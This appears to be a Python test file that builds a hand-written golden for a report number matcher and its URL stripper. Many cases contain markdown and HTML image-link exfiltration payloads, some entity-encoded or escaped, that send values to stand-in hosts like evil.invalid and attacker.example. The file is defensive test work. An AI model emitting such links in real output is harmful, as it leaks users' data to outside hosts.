"""M5-2 ruling 10: `contracts/golden/number_matcher.v1.json`, the number matcher's golden (docs/contracts/M5a.md 6.5).

Its cases are 6.5's and Revisions 3 to 5's (M5a.md:498-514), M5-1 ruling 3 (d)'s table, M5-2 ruling 8's three, S1's and S2's,
M5a Revision 17's ruling 16's (its two probe strings, R1-3's blockquote, the escaped tag, and (A) to (H); S1's forms follow
its rewrite, which writes an anchor after a removal escaped; K7's case, whose `cut_text` lists number tokens only, and one
whose markers stand before `(` and `:`, written escaped so that no marker makes a link, an image or a definition), and three
from M5-2's review (a false claim's traceable token;
a fact claim's array over and at GROUNDING_LOCATOR_MAX, a reading raised with the lead), and M5a Revision 18's: ruling
42's two (a suffixed number is cut whole; an ordinal is no token), ruling 41's four (`p_primary` follows the claim's pointer;
the fourth is B-2's; two more from the review pin the pointer-"" branch), the lead's rulings B1's and B2's one each
(2026-11-18) and, under `anchor_sentences`, ruling 34's three and the lead's ruling A5's three. Each expected `NumberMatch` is
written out by hand below (the token texts, statuses and untraced entries; offsets come from finding those texts in the
text, and `cut_text` from M4b section 6.3's format), never produced by `match_numbers`; DSA_WRITE_SCHEMAS=1 rewrites the file
from them. Each case is replayed from the file: `SourceValues` come from `source_values` over the case's `artifacts`, so the
golden pins the pointer walk as well as the matcher."""
from __future__ import annotations

import dataclasses
import hashlib
import json
import math
import os
from pathlib import Path

import pytest

from ds_agents.artifacts.numbers import REMOVED, number_tokens
from ds_agents.checks.claims import GROUNDING_LOCATOR_MAX, anchor_sentences, match_numbers, source_values, strip_urls
from ds_agents.checks.models import prereg_projection
from ds_agents.plan.canonical import jcs
from ds_agents.plan.ir import Claim, Hypothesis, Preregistration
from tests.checks.test_claims import holds, outside_code

GOLDEN = Path(__file__).resolve().parents[2] / "contracts" / "golden" / "number_matcher.v1.json"
FIG = "art://demo/run_01JCX8Z4M6Q9R2T5V7W0Y3A1BD/viz.chart.plot/figure"
URL = "<url removed>"
MARK = "(url removed)"                                   # ruling 16's marker line
TRACED = "Hedges g = 0.6912[^g]"
BT = "`" * 3
ENTITY_IMAGE = "    ![y](&#47;&#47;evil.invalid/p?v=0.6912)"   # F1's indented image: code while its line stays indented code

R_G = {"p": 0.03, "g": 0.6912, "ci": [0.41, 0.97], "n": [500, 500]}
R_RISK = {"risk_difference": 0.0035, "relative_risk": 1.085, "ci": [0.0011, 0.0059], "ci_level": 0.95}
R_MD = {"mean_difference": 0.35, "ci": [0.11, 0.59], "ci_level": 0.95}
R_CI = {"rd": 0.0035, "ci": [-0.0007, 0.0077], "ci_level": 0.95}
R_LV = {"interval_levels": [0.8, 0.95]}
R_BOOT = {"boot": [round(0.5 + i / 100, 2) for i in range(50)]}                  # 0.5 to 0.99: a bootstrap sample
R_EDGE = {"boot": R_BOOT["boot"][:GROUNDING_LOCATOR_MAX]}                         # 0.5 to 0.69
PARAMS = {"alpha": 0.05, "power": 0.8, "planned_ratios": [0.5, 0.5]}
R_P41 = {"p": 0.01, "secondary": {"conv_7d": {"lift": 0.02, "p": 0.30}}}         # ruling 41: a primary p beside a secondary one
R_ALPHA = {"p": 0.01, "alpha": 0.05}
R_NESTED = {"alpha": 0.05, "secondary": {"p": 0.01}}
R_BOTH = {"p": 0.01, "alpha": 0.05, "secondary": {"p": 0.30}}
R34_TABLE = "| Metric | Value |\n|---|---|\n| Relative lift | 0.5 pp[^c1] |\n"


def sha(value) -> str:
    return hashlib.sha256(jcs(value)).hexdigest()


def source(value, pointer: str) -> str:
    return f"art://demo/sha256/{sha(value)}" + (f"#{pointer}" if pointer else "")


def fact(cid: str, value, pointer: str) -> Claim:
    return Claim(id=cid, text=f"claim {cid}", kind="fact", sources=(source(value, pointer),))


def number(cid: str, stated: float, value, pointer: str) -> Claim:
    return Claim(id=cid, text=f"claim {cid}", kind="number", value=stated, sources=(source(value, pointer),))


def numeric_leaves(value) -> list[float]:
    out: list[float] = []
    stack = [value]
    while stack:
        item = stack.pop()
        if isinstance(item, dict):
            stack.extend(reversed(list(item.values())))
        elif isinstance(item, list):
            stack.extend(reversed(item))
        elif isinstance(item, int | float) and not isinstance(item, bool):
            out.append(float(item))
    return out


def prereg_numbers(*, hypotheses: bool) -> list[float]:
    h = (Hypothesis(id="H1", claim="B converts better than A", family="two_proportion_z"),) if hypotheses else ()
    return numeric_leaves(prereg_projection(Preregistration(primary_metric="conversion", hypotheses=h)))


def case(name: str, text: str, tokens=(), *, claims=(), artifacts=(), params=None, request="", prereg=(), figures=(),
         stripped=None, untraced=None, false_claims=(), request_literals=(), unknown_anchors=(), coarse=()) -> dict:
    """One golden case. `tokens` is every token of the text after URL removal (`stripped`, else `text`), in order, as
    `(NumberToken.text, claim id, status)`; `untraced` lists `text[start:number_end]` of each untraced token and each
    `<url removed>`, in text order (by default the untraced tokens' texts)."""
    body = text if stripped is None else stripped
    bindings, cursor = [], 0
    for token_text, claim_id, status in tokens:
        start = body.index(token_text, cursor)
        cursor = start + len(token_text)
        bindings.append({"start": start, "end": cursor, "text": token_text, "claim_id": claim_id, "status": status})
    if untraced is None:
        untraced = [b["text"] for b in bindings if b["status"] == "untraced"]
    listed = [u for u in untraced if u != URL]              # K7: the list prints number tokens only
    numbers = iter(listed)
    pieces, cursor = [], 0
    for b in bindings:
        if b["status"] == "untraced":
            printed = next(numbers)
            after = b["start"] + len(printed)                   # outside code, a `(` or `:` right after a marker is escaped
            pieces += [body[cursor:b["start"]], REMOVED + "\\" * (body[after:after + 1] in ("(", ":"))]
            cursor = after
    cut = body if not listed else ("".join(pieces) + body[cursor:]).rstrip("\n") + "\n\n## Numbers removed\n\n" + "".join(
        f"- {u}\n" for u in listed)
    return {"name": name, "text": text, "params": params or {}, "request": request, "prereg_numbers": list(prereg),
            "figures": list(figures), "artifacts": {sha(a): a for a in artifacts},
            "claims": [c.model_dump(mode="json") for c in claims],
            "expected": {"bindings": bindings, "untraced": list(untraced), "unknown_anchors": list(unknown_anchors),
                         "false_claims": list(false_claims), "request_literals": list(request_literals), "cut_text": cut,
                         "coarse": list(coarse)}}


def s1(name: str, text: str, stripped: str, tokens=(), *, untraced=(URL,)) -> dict:
    """An S1 or ruling 16 form: claim `g` cites 0.6912 and `FIG` is the step's one figure."""
    return case(name, text, tokens, claims=[fact("g", R_G, "/g")], artifacts=[R_G], figures=[FIG], stripped=stripped,
                untraced=list(untraced))


def cases() -> list[dict]:
    p1 = {"p": 0.0268, "g": 0.6912}
    risk = [number("rd", 0.0035, R_RISK, "/risk_difference"), number("ci", 0.0059, R_RISK, "/ci")]
    risk_facts = [fact("rd", R_RISK, "/risk_difference"), fact("ci", R_RISK, "/ci")]
    risk_text = "Risk difference 0.0035[^rd] (95% CI 0.0011 to 0.0059)[^ci]."
    risk_tokens = [("0.0035", "rd", "traced"), ("95%", None, "literal"), ("0.0011", "ci", "traced"), ("0.0059", "ci", "traced")]
    return [
        # M4b section 11's M4-5p cases, restated with anchors
        case("m45p_hedges_g", "p = 0.027[^p], Hedges g = 0.71[^g]", [("0.027", "p", "traced"), ("0.71", "g", "untraced")],
             claims=[fact("p", p1, "/p"), fact("g", p1, "/g")], artifacts=[p1]),
        case("m45p_p_leading_dot", "p = .027[^p]", [(".027", "p", "traced")], claims=[fact("p", {"p": 0.0268}, "/p")],
             artifacts=[{"p": 0.0268}]),
        case("m45p_p_below_a_bound_removed", "p < .001[^p]", [(".001", "p", "untraced")], claims=[fact("p", {"p": 0.27}, "/p")],
             artifacts=[{"p": 0.27}]),
        case("m45p_p_below_a_bound_kept", "p < 0.001[^p]", [("0.001", "p", "traced")], claims=[fact("p", {"p": 3e-9}, "/p")],
             artifacts=[{"p": 3e-9}]),
        case("m45p_p_below_a_bound_underflow", "p < 0.001[^p]", [("0.001", "p", "traced")],
             claims=[fact("p", {"p": 0.0}, "/p")], artifacts=[{"p": 0.0}]),
        case("m45p_only_the_primary_p_supports_an_inequality", "the difference is significant (p < 0.001)[^p]",
             [("0.001", "p", "untraced")], claims=[fact("p", {"p": 0.31, "srm_p": 0.0004}, "/p")],
             artifacts=[{"p": 0.31, "srm_p": 0.0004}]),
        case("m45p_exponent_removed", "p = 2.1e-8[^p]", [("2.1e-8", "p", "untraced")], claims=[fact("p", {"p": 0.03}, "/p")],
             artifacts=[{"p": 0.03}]),
        case("m45p_exponent_kept", "p = 2.1e-8[^p]", [("2.1e-8", "p", "traced")], claims=[fact("p", {"p": 2.06e-8}, "/p")],
             artifacts=[{"p": 2.06e-8}]),
        case("m45p_a_param_never_traces_a_p_claim", "p-value: 0.05[^p]", [("0.05", "p", "untraced")],
             claims=[fact("p", {"p": 0.0012}, "/p")], artifacts=[{"p": 0.0012}], params={"alpha": 0.05}),
        case("m45p_p_greater_than_a_param", "p > 0.05[^p]", [("0.05", "p", "untraced")],
             claims=[fact("p", {"p": 0.0012}, "/p")], artifacts=[{"p": 0.0012}], params={"alpha": 0.05}),
        case("m45p_rounding_is_a_tolerance", "The estimate was 2.68[^e].", [("2.68", "e", "traced")],
             claims=[fact("e", {"estimate": 2.675}, "/estimate")], artifacts=[{"estimate": 2.675}]),
        case("m45p_ci_with_unicode_minus", "95 % CI −0.0007 to +0.0077[^ci]",
             [("95 %", None, "literal"), ("−0.0007", "ci", "traced"), ("+0.0077", "ci", "traced")],
             claims=[fact("ci", R_CI, "/ci")], artifacts=[R_CI]),
        case("m45p_percentage_points", "B converted 0.35 pp[^rd] more than A (95 % CI −0.07 to +0.77 pp)[^ci]",
             [("0.35 pp", "rd", "traced"), ("95 %", None, "literal"), ("−0.07", "ci", "traced"), ("+0.77 pp", "ci", "traced")],
             claims=[fact("rd", R_CI, "/rd"), fact("ci", R_CI, "/ci")], artifacts=[R_CI]),
        case("m45p_hyphen_range", "CI 0.12-0.45[^ci]", [("0.12", "ci", "traced"), ("0.45", "ci", "traced")],
             claims=[fact("ci", {"ci": [0.12, 0.45]}, "/ci")], artifacts=[{"ci": [0.12, 0.45]}]),
        # 6.5's own cases
        case("swapped_label_whole_artifact", "Hedges g = 0.03[^g]", [("0.03", "g", "untraced")],
             claims=[number("g", 0.6912, R_G, "")], artifacts=[R_G]),
        case("range_with_one_anchor", "The interval was 0.41 to 0.97[^ci].", [("0.41", "ci", "traced"), ("0.97", "ci", "traced")],
             claims=[fact("ci", R_G, "/ci")], artifacts=[R_G]),
        case("unanchored_figure_equal_to_a_param", "We used alpha 0.05 throughout.", [("0.05", None, "literal")],
             params={"alpha": 0.05}),
        case("anchor_inside_a_code_span_is_ignored", "Hedges g was 0.6912 `[^g]`.", [("0.6912", None, "untraced")],
             claims=[fact("g", R_G, "/g")], artifacts=[R_G]),
        case("percent_equal_to_a_param_not_named", "Treatment lifted conversion by 5%.", [("5%", None, "untraced")],
             params=PARAMS, untraced=["5"]),
        case("pp_equal_to_a_param_not_named", "The lift was 0.5 pp.", [("0.5 pp", None, "untraced")], params=PARAMS,
             untraced=["0.5"]),
        case("image_url_removed", "![x](//attacker.example/p.png?v=0.6912)", (), stripped="x", untraced=[URL]),
        case("request_literal", "The lift was 12%.", [("12%", None, "literal")],
             request="Last quarter's lift was 12%; did exp_42 beat it?", request_literals=["12%"]),
        # Revision 3
        case("risk_swapped_label", "The risk difference was 1.085 and the relative risk 0.0035[^rr].",
             [("1.085", None, "untraced"), ("0.0035", "rr", "untraced")],
             claims=[number("rr", 1.085, R_RISK, "/relative_risk")], artifacts=[R_RISK]),
        case("risk_users_per_arm", "With 24,000 users per arm, the relative risk was 1.085[^rr].",
             [("24,000", None, "untraced"), ("1.085", "rr", "traced")],
             claims=[number("rr", 1.085, R_RISK, "/relative_risk")], artifacts=[R_RISK]),
        case("risk_ci_number_claims", risk_text, risk_tokens, claims=risk, artifacts=[R_RISK]),
        # Revision 4: the pre-registration alpha and its twin with no hypotheses
        case("prereg_alpha_literal", "## Pre-registration\n\nα = 0.05\n", [("0.05", None, "literal")],
             prereg=prereg_numbers(hypotheses=True)),
        case("prereg_alpha_without_hypotheses", "## Pre-registration\n\nα = 0.05\n", [("0.05", None, "untraced")],
             prereg=prereg_numbers(hypotheses=False)),
        # Revision 5: interval levels anchored at /interval_levels, and the same sentence unanchored
        case("interval_levels_anchored", "80% and 95% prediction intervals[^lv]",
             [("80%", "lv", "traced"), ("95%", "lv", "traced")], claims=[fact("lv", R_LV, "/interval_levels")], artifacts=[R_LV]),
        case("interval_levels_unanchored", "80% and 95% prediction intervals",
             [("80%", None, "untraced"), ("95%", None, "untraced")], claims=[fact("lv", R_LV, "/interval_levels")],
             artifacts=[R_LV], untraced=["80", "95"]),
        # M5-1 ruling 3 (d): fact claims at a leaf or a numeric array
        case("fact_at_a_leaf", "Hedges g = 0.6912[^g]", [("0.6912", "g", "traced")], claims=[fact("g", R_G, "/g")],
             artifacts=[R_G]),
        case("fact_swapped_label", "Hedges g = 0.03[^g]", [("0.03", "g", "untraced")], claims=[fact("g", R_G, "/g")],
             artifacts=[R_G]),
        case("fact_citing_the_whole_artifact", "Hedges g = 0.6912[^g]. Hedges g = 0.03[^g].",
             [("0.6912", "g", "untraced"), ("0.03", "g", "untraced")], claims=[fact("g", R_G, "")], artifacts=[R_G]),
        case("fact_p_at_p", "p = 0.03[^p]", [("0.03", "p", "traced")], claims=[fact("p", R_G, "/p")], artifacts=[R_G]),
        case("fact_p_rounded", "p = 0.003[^p]", [("0.003", "p", "traced")], claims=[fact("p", {"p": 0.0031}, "/p")],
             artifacts=[{"p": 0.0031}]),
        case("fact_mean_difference_and_ci", "Mean difference 0.35[^md] (95% CI 0.11 to 0.59)[^ci].",
             [("0.35", "md", "traced"), ("95%", None, "literal"), ("0.11", "ci", "traced"), ("0.59", "ci", "traced")],
             claims=[fact("md", R_MD, "/mean_difference"), fact("ci", R_MD, "/ci")], artifacts=[R_MD]),
        case("fact_risk_ci", risk_text, risk_tokens, claims=risk_facts, artifacts=[R_RISK]),
        case("fact_at_an_object", "control 500[^n]", [("500", "n", "untraced")],
             claims=[fact("n", {"n": {"control": 500, "treatment": 520}}, "/n")],
             artifacts=[{"n": {"control": 500, "treatment": 520}}]),
        # M5-2 ruling 8: a p token is never literal
        case("p_token_never_literal", "The effect was significant (p < 0.05, alpha = 0.05).",
             [("0.05", None, "untraced"), ("0.05", None, "literal")], params={"alpha": 0.05}),
        case("p_token_never_literal_in_pre_registration", "## Pre-registration\n\nReject H0 when p < 0.05.\nα = 0.05\n",
             [("0.05", None, "untraced"), ("0.05", None, "literal")], prereg=prereg_numbers(hypotheses=True)),
        case("p_token_never_a_request_literal", "The result: p < 0.05.", [("0.05", None, "untraced")],
             request="Is p < 0.05?"),
        # S1: targets as CommonMark resolves them, each with [^g] and a source of 0.6912
        # (ruling 16: a rewritten line is written escaped, its anchor too; raw HTML's lines become the marker line; a
        # refused image and its refused definition are two removals)
        s1("s1_decimal_entities", "![x](&#47;&#47;evil.ex/p?v=0.6912)[^g]", "x\\[^g\\]"),
        s1("s1_backslash_escapes", "![x](\\/\\/evil.ex/p?v=0.6912)[^g]", "x\\[^g\\]"),
        s1("s1_reference_definition", "![x][r][^g]\n\n[r]: //evil.ex/p?v=0.6912", "x\\[^g\\]\n\n", untraced=(URL, URL)),
        s1("s1_hex_entities", "![x](&#x2F;&#x2F;evil.ex/p?v=0.6912)[^g]", "x\\[^g\\]"),
        s1("s1_angle_destination", "![x](<//evil.ex/p?v=0.6912>)[^g]", "x\\[^g\\]"),
        s1("s1_upper_case_scheme", "See HTTPS://evil.ex/?v=0.6912[^g]", "See \\[^g\\]"),
        s1("s1_raw_html_as_text", "<img src='//evil.ex/?v=0.6912'>[^g]", MARK),
        s1("s1_figure_ref_with_a_query", f"![c]({FIG}?v=1)[^g]", "c\\[^g\\]"),
        case("s1_figure_ref_kept", f"![c]({FIG}) shows g = 0.6912[^g]", [("0.6912", "g", "traced")],
             claims=[fact("g", R_G, "/g")], artifacts=[R_G], figures=[FIG]),
        # M5a Revision 17's ruling 16: raw HTML goes first, by whole lines; the two probe strings, R1-3's blockquote and the
        # escaped tag, with `.invalid` hosts
        s1("r16_link_inside_a_raw_tag", '<x y="[l](//evil.invalid/q)">[^g]', MARK),
        s1("r16_entities_inside_a_raw_tag", "<img src='&#47;&#47;evil.invalid/?v=0.6912'>[^g]", MARK),
        s1("r16_raw_tag_over_two_blockquote_lines",
           "> The lift was 0.69[^g] <img\n> src='&#47;&#47;evil.invalid/p?v=0.69'> here.", MARK),
        s1("r16_escaped_tag_is_written_back_escaped", "&lt;img src=x onerror=y&gt; [a](//evil.invalid/q)",
           "&lt;img src=x onerror=y&gt; a"),
        # F1's four forms. (A): the comment goes, the code span stays, its numbers are tokens (S2)
        s1("r16_a_comment_before_a_code_span", "Intro.\n\n<!-- c -->\n`<img src=&#47;&#47;evil.invalid/p?v=0.6912>`[^g]",
           f"Intro.\n\n{MARK}\n`<img src=&#47;&#47;evil.invalid/p?v=0.6912>`[^g]",
           [("47", None, "untraced"), ("47", None, "untraced"), ("0.6912", "g", "traced")], untraced=(URL, "47", "47")),
        # (B) and its twin: the rewrite leaves a fence opener, the fences after it move, and the re-check takes the line
        # that came to life (the tag as an `html_block`, which runs to the next blank line, over the last fence line too)
        s1("r16_b_rewrite_opens_a_fence_over_raw_html",
           f"{TRACED}\n\n![](//evil.invalid/a){BT}\n\n{BT}\n<img src=\"&#47;&#47;evil.invalid/p?v=0.6912\">\n{BT}",
           f"{TRACED}\n\n{BT}\n\n{BT}\n{MARK}", [("0.6912", "g", "traced")], untraced=(URL, URL)),
        s1("r16_b_rewrite_opens_a_fence_over_an_image",
           f"{TRACED}\n\n![](//evil.invalid/a){BT}\n\n{BT}\n![y](//evil.invalid/q?v=0.6912)\n{BT}",
           f"{TRACED}\n\n{BT}\n\n{BT}\n{MARK}\n{BT}", [("0.6912", "g", "traced")], untraced=(URL, URL)),
        # (C): the rewrite starts a list item, and the indented image after it is list content
        s1("r16_c_rewrite_starts_a_list_item", f"{TRACED}\n\n![](//evil.invalid/a)- x\n\n{ENTITY_IMAGE}",
           f"{TRACED}\n\n- x\n\n{MARK}", [("0.6912", "g", "traced")], untraced=(URL, URL)),
        # (D): the heading keeps its marks, so the next line stays code
        s1("r16_d_heading_keeps_its_prefix", f"{TRACED}\n\n# [a](//evil.invalid/q)\n{ENTITY_IMAGE}",
           f"{TRACED}\n\n# a\n{ENTITY_IMAGE}",
           [("0.6912", "g", "traced"), ("47", None, "untraced"), ("47", None, "untraced"), ("0.6912", None, "untraced")],
           untraced=(URL, "47", "47", "0.6912")),
        # round 3's (E) and (F): the rewrite joins a bare URL no child held; (G): a title goes from a target that stays
        s1("r16_e_rewrite_joins_www", "The lift ww[](//e.invalid/x)w.evil.invalid/p?v=0.6912 here.[^g]", MARK,
           untraced=(URL, URL)),
        s1("r16_f_link_text_joins_www", "www[.x.invalid/p?v=0.6912](//evil.invalid/q)[^g]", MARK, untraced=(URL, URL)),
        s1("r16_g_titled_claim_link", '[why](#claim-g "&#97;bcdefgh12345678")[^g]', "[why](#claim-g)\\[^g\\]"),
        s1("r16_g_titled_figure", f'![c]({FIG} "t")[^g]', f"![c]({FIG})\\[^g\\]"),
        s1("r16_g_titled_definition", '[x][r][^g]\n\n[r]: #claim-g "t"', "[x](#claim-g)\\[^g\\]\n\n", untraced=(URL, URL)),
        # round 4's (H): a refused link nested in a kept image's alt is one removal, its title with it
        s1("r16_h_link_nested_in_an_alt", f'![a [x](//evil.invalid/q?v=0.6912 "t") b]({FIG})[^g]',
           f"![a x b]({FIG})\\[^g\\]"),
        # round 4's K7: a removed URL and an untraced number; the list prints the number only, so `cut_text` is clean
        s1("r16_k7_cut_text_lists_numbers_only", f"{TRACED} and 0.5 more.\n\n![x](//evil.invalid/p?v=0.6912)\n",
           f"{TRACED} and 0.5 more.\n\nx\n", [("0.6912", "g", "traced"), ("0.5", None, "untraced")], untraced=("0.5", URL)),
        # K7 for a marker's brackets: before `(` they would be a link or an image, before `:` a reference definition
        s1("r16_k7_marker_before_a_bracket_or_a_colon",
           f"{TRACED}. The mean was 3.2(SD) and !0.5(https:e.invalid/p.png); ratio 2:1.",
           f"{TRACED}. The mean was 3.2(SD) and !0.5(https:e.invalid/p.png); ratio 2:1.",
           [("0.6912", "g", "traced"), ("3.2", None, "untraced"), ("0.5", None, "untraced"), ("2", None, "untraced"),
            ("1", None, "untraced")], untraced=("3.2", "0.5", "2", "1")),
        # S2: a number in code is traced or cut, as at T1
        case("s2_number_in_code", "The mean was `7319.86`.", [("7319.86", None, "untraced")]),
        # M5-2's review: a false number claim cuts a token that would trace its leaf (rule 5); a fact claim's array source
        # traces only up to GROUNDING_LOCATOR_MAX numbers, as a number claim's locator (a sample cited whole is coarse)
        case("false_claim_cuts_a_traceable_token", "Hedges g = 0.69[^g].", [("0.69", "g", "untraced")],
             claims=[number("g", 0.6913, {"g": 0.6912}, "/g")], artifacts=[{"g": 0.6912}], false_claims=["g"]),
        case("fact_at_a_long_array_is_coarse", "Hedges g was 0.81[^g].", [("0.81", "g", "untraced")],
             claims=[fact("g", R_BOOT, "/boot")], artifacts=[R_BOOT], coarse=["g"]),
        case("fact_at_an_array_of_the_bound_traces", "Hedges g was 0.61[^g].", [("0.61", "g", "traced")],
             claims=[fact("g", R_EDGE, "/boot")], artifacts=[R_EDGE]),
        # M5a Revision 18's ruling 42: a number with a suffix is one token, never traced and cut whole; an ordinal is none
        case("r18_suffixed_number_is_cut_whole", "Revenue rose by $1.2M[^c].", [("1.2M", "c", "untraced")],
             claims=[fact("c", {"revenue": 1.2}, "/revenue")], artifacts=[{"revenue": 1.2}]),
        case("r18_ordinal_is_no_token", "The 95th percentile was 12.5[^c].", [("12.5", "c", "traced")],
             claims=[fact("c", {"q95": 12.5}, "/q95")], artifacts=[{"q95": 12.5}]),
        # ruling 41: p_primary follows the claim's pointer; the first two traced through the top-level p before it
        case("r18_p_primary_at_a_secondary_p", "p < .05[^c]", [(".05", "c", "untraced")],
             claims=[fact("c", R_P41, "/secondary/conv_7d/p")], artifacts=[R_P41]),
        case("r18_p_primary_at_a_secondary_lift", "p < .05[^c]", [(".05", "c", "untraced")],
             claims=[fact("c", R_P41, "/secondary/conv_7d/lift")], artifacts=[R_P41]),
        case("r18_p_primary_at_the_top_level_p", "p < .05[^c]", [(".05", "c", "traced")],
             claims=[fact("c", R_P41, "/p")], artifacts=[R_P41]),
        case("r18_p_primary_of_a_number_claim_citing_the_whole_artifact", "p < .05[^c]", [(".05", "c", "traced")],
             claims=[number("c", 0.05, R_ALPHA, "")], artifacts=[R_ALPHA]),
        # the review's B3: the fourth holds one `p` leaf in all, so these two pin that "" reads the top-level p and no other
        case("r18_p_primary_of_the_whole_artifact_is_no_nested_p", "p < .05[^c]", [(".05", "c", "untraced")],
             claims=[number("c", 0.05, R_NESTED, "")], artifacts=[R_NESTED]),
        case("r18_p_primary_of_the_whole_artifact_is_the_top_level_p_beside_a_nested_one", "p < .05[^c]",
             [(".05", "c", "traced")], claims=[number("c", 0.05, R_BOTH, "")], artifacts=[R_BOTH]),
        # the lead's rulings B1 and B2 (2026-11-18): an anchor before the scale word hides nothing, and a range before one
        # is cut whole, though the claim's source holds every number
        case("b1_anchor_before_a_scale_word_is_cut", "Revenue was 1.2[^c] million.", [("1.2", "c", "untraced")],
             claims=[fact("c", {"revenue": 1.2}, "/revenue")], artifacts=[{"revenue": 1.2}]),
        case("b2_between_a_and_b_million_cuts_both", "Revenue was between 1.2 and 1.5 million[^c].",
             [("1.2", "c", "untraced"), ("1.5", "c", "untraced")],
             claims=[fact("c", {"range": [1.2, 1.5]}, "/range")], artifacts=[{"range": [1.2, 1.5]}]),
    ]


def sentence_cases() -> list[dict]:
    """M5a Revision 18's ruling 34: `anchor_sentences(text, figures=())`, each expected mapping written by hand."""
    return [
        {"name": "r34_anchor_in_a_code_span", "text": "Hedges g was 0.6912 `[^g]`.", "figures": [], "expected": {}},
        {"name": "r34_anchor_in_a_list_item", "text": "Findings:\n\n- The lift was 0.5 pp[^c1].\n- Nothing else moved.\n",
         "figures": [], "expected": {"c1": ["- The lift was 0.5 pp."]}},
        {"name": "r34_anchor_in_a_table_cell", "text": R34_TABLE, "figures": [],
         "expected": {"c1": ["Metric | Value\nRelative lift | 0.5 pp"]}},
        # the lead's ruling A5 (2026-11-18): an anchor alone after the full stop, with and without a previous sentence in
        # its paragraph, and a footnote-definition line
        {"name": "a5_anchor_after_the_full_stop_takes_the_previous_sentence", "text": "The lift was 0.5 pp. [^c1]\n",
         "figures": [], "expected": {"c1": ["The lift was 0.5 pp."]}},
        {"name": "a5_anchor_with_no_previous_sentence_in_its_paragraph_is_dropped",
         "text": "Results\n\n[^c1]\n\nNothing else moved[^c2].\n", "figures": [],
         "expected": {"c2": ["Nothing else moved."]}},
        {"name": "a5_footnote_definition_line_gives_no_entry", "text": "Text 0.5[^c1].\n\n[^c1]: result.json /lift\n",
         "figures": [], "expected": {"c1": ["Text 0.5."]}},
    ]


def golden_document() -> dict:
    return {"source": "docs/contracts/M5a.md 6.5 and Revision 16's M5-2 ruling 10. A case's SourceValues are source_values("
                      "artifacts[<sha>], <pointer>) for each claim source art://<project>/sha256/<sha>#<pointer> whose sha is a "
                      "key of artifacts (the computed artifact sources; any other source has none); request_numbers are the "
                      "finite values of number_tokens(request); figures are the step's figure.png refs. The expected "
                      "NumberMatch is written by hand in tests/checks/test_number_matcher_golden.py, not produced by "
                      "match_numbers.",
            "cases": cases(), "anchor_sentences": sentence_cases()}


def test_the_golden_holds_the_hand_written_cases():
    assert prereg_numbers(hypotheses=True) == [0.05] and prereg_numbers(hypotheses=False) == []
    document = golden_document()
    if os.environ.get("DSA_WRITE_SCHEMAS") == "1":
        GOLDEN.write_bytes((json.dumps(document, indent=1, ensure_ascii=True) + "\n").encode("ascii"))
    assert json.loads(GOLDEN.read_text(encoding="utf-8")) == document


def _golden_cases() -> list[dict]:
    return json.loads(GOLDEN.read_text(encoding="utf-8"))["cases"] if GOLDEN.exists() else []


@pytest.mark.parametrize("c", _golden_cases(), ids=lambda c: c["name"])
def test_every_golden_case_holds(c):
    claims = [Claim.model_validate(x) for x in c["claims"]]
    sources = {}
    for claim in claims:
        for s in claim.sources:
            head, _, pointer = s.partition("#")
            key = head.rsplit("/", 1)[-1]
            if s.startswith("art://") and key in c["artifacts"]:
                sources[s] = source_values(c["artifacts"][key], pointer)
    m = match_numbers(c["text"], claims, sources, params=c["params"],
                      request_numbers=[t.value for t in number_tokens(c["request"]) if math.isfinite(t.value)],
                      prereg_numbers=c["prereg_numbers"], figures=c["figures"])
    assert json.loads(json.dumps(dataclasses.asdict(m))) == c["expected"]


@pytest.mark.parametrize("c", _golden_cases(), ids=lambda c: c["name"])
def test_every_golden_text_strips_to_a_clean_stable_result(c):
    """Ruling 16's golden clause, for each of its cases and every other one."""
    cut, removed = strip_urls(c["text"], figures=c["figures"])
    assert removed == c["expected"]["untraced"].count(URL)
    assert holds(cut, c["figures"]) and "evil" not in outside_code(cut) and "attacker" not in outside_code(cut)
    if c["name"].startswith(("s1_", "r16_")) and not c["name"].startswith(("r16_a_", "r16_d_")):
        assert "evil" not in cut                             # (A) and (D) keep it in code (O4)


@pytest.mark.parametrize("c", _golden_cases(), ids=lambda c: c["name"])
def test_every_golden_cut_text_comes_back_from_strip_urls_unchanged(c):
    """Ruling 16's K7: `cut_text` lists number tokens only, so passed through `strip_urls` with the same `figures` it comes
    back unchanged with count 0 (M5-11's grounded input is `cut_text` already)."""
    cut = c["expected"]["cut_text"]
    assert URL not in cut and strip_urls(cut, figures=c["figures"]) == (cut, 0)
    if c["name"] == "r16_k7_cut_text_lists_numbers_only":
        assert c["expected"]["untraced"] == ["0.5", URL] and cut.endswith("\n\nx\n\n## Numbers removed\n\n- 0.5\n")
    if c["name"] == "r16_k7_marker_before_a_bracket_or_a_colon":
        assert cut.startswith(f"{TRACED}. The mean was {REMOVED}\\(SD) and !{REMOVED}\\(https:e.invalid/p.png); "
                              f"ratio {REMOVED}\\:{REMOVED}.\n")


def test_the_golden_exists_and_names_its_cases_once():
    names = [c["name"] for c in _golden_cases()]
    assert len(names) == len(set(names)) == len(cases())


def _golden_sentences() -> list[dict]:
    return json.loads(GOLDEN.read_text(encoding="utf-8")).get("anchor_sentences", []) if GOLDEN.exists() else []


@pytest.mark.parametrize("c", _golden_sentences(), ids=lambda c: c["name"])
def test_every_golden_anchor_sentences_case_holds(c):
    out = anchor_sentences(c["text"], figures=c["figures"])
    assert {k: list(v) for k, v in out.items()} == c["expected"]


def test_the_golden_holds_rulings_34_41_and_42s_cases():
    assert [c["name"] for c in _golden_sentences()] == [c["name"] for c in sentence_cases()] and len(sentence_cases()) == 6
    by_name = {c["name"]: c["expected"] for c in _golden_cases()}
    assert by_name["r18_suffixed_number_is_cut_whole"]["untraced"] == ["1.2M"]
    assert [b["text"] for b in by_name["r18_ordinal_is_no_token"]["bindings"]] == ["12.5"]
    assert [by_name[n]["bindings"][0]["status"] for n in by_name if n.startswith("r18_p_primary_")] == [
        "untraced", "untraced", "traced", "traced", "untraced", "traced"]
